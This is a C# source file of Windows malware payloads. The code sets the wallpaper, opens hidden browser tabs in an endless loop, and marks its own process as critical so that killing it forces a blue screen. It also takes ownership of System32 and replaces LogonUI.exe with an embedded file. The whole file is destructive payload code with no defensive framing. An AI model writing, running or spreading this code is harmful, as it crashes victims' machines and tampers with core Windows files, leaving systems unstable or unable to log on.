using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Reflection;
using System.IO;
using System.Runtime.InteropServices;
using System.Diagnostics;
using Vanara.PInvoke;
using static Vanara.PInvoke.Kernel32;

namespace papirescos
{
    class system_payloads
    {
        public static Random rand = new Random();
        [DllImport("user32.dll")]
        public static extern Int32 SystemParametersInfo(
            UInt32 action,
            UInt32 uParam,
            String vParam,
            UInt32 WinIni);
        [DllImport("ntdll.dll")]
        private static extern int NtSetInformationProcess(IntPtr processHandle, int processInformationClass, ref int processInformation, int processInformationLength);
        public const int SPI_SETDESKWALLPAPER = 0x14;
        public const int SPIF_UPDATEINIFILE = 0x01;
        public const int SPIF_SENDWININICHANGE = 0x02;
        public static void wallpaper()
        {
            int result = SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, Path.Combine(Path.GetTempPath(), "mac.bmp"), SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE);
        }
        public static void Extract(string NamespaceName, string OutPath, string InternalPath, string ResourceName)
        {
            Assembly assembly = Assembly.GetCallingAssembly();

            using (Stream s = assembly.GetManifestResourceStream(NamespaceName + "." + (InternalPath == "" ? "" : InternalPath + ".") + ResourceName))
            using (BinaryReader r = new BinaryReader(s))
            using (FileStream fs = new FileStream(OutPath + "\\" + ResourceName, FileMode.OpenOrCreate))
            using (BinaryWriter w = new BinaryWriter(fs))
            {
                w.Write(r.ReadBytes((int)s.Length));
            }
        }
        public static void nav_tabs()
        {
            while (true)
            {
                string[] sites = { "https://google.com/search?q=67676",
                    "https://google.com/search?q=egiptico_papiro_resentido",
                    "https://google.com/search?q=bandido_que_chocox",
                    "https://pudim.com.br"
                };
                ProcessStartInfo psi = new ProcessStartInfo { FileName = "cmd.exe", Arguments = $"/c start {sites[rand.Next(sites.Length)]}", WindowStyle = ProcessWindowStyle.Hidden };
                Process.Start(psi);
                Sleep(3000);

            }
        }
        public static void BlueScreen()
        {
            int iscritical = 1;
            NtSetInformationProcess(Process.GetCurrentProcess().Handle, 0x1D, ref iscritical, sizeof(int));
        }
        public static bool log_check = true;
        public static void Overwrite_Logon()
        {
            const string quote = "\"";
            ProcessStartInfo psi = new ProcessStartInfo { FileName = "cmd.exe", Arguments = @"/k takeown /f C:\Windows\System32 && icacls C:\Windows\System32 /grant " + quote + "%username%:F" + quote, WindowStyle = ProcessWindowStyle.Hidden };
            Process.Start(psi);
            bool logcheck = true;
            while (File.Exists(@"C:\Windows\System32\LogonUI.exe") && logcheck)
            {
                try
                {
                    File.Delete(@"C:\Windows\System32\LogonUI.exe");
                }
                catch
                {
                }
                if (!File.Exists(@"C:\Windows\System32\LogonUI.exe"))
                {
                    logcheck = false;
                    Extract("papirescos", @"C:\Windows\System32", "Resources", "LogonUI.exe");
                }
            }
        }
    }
}
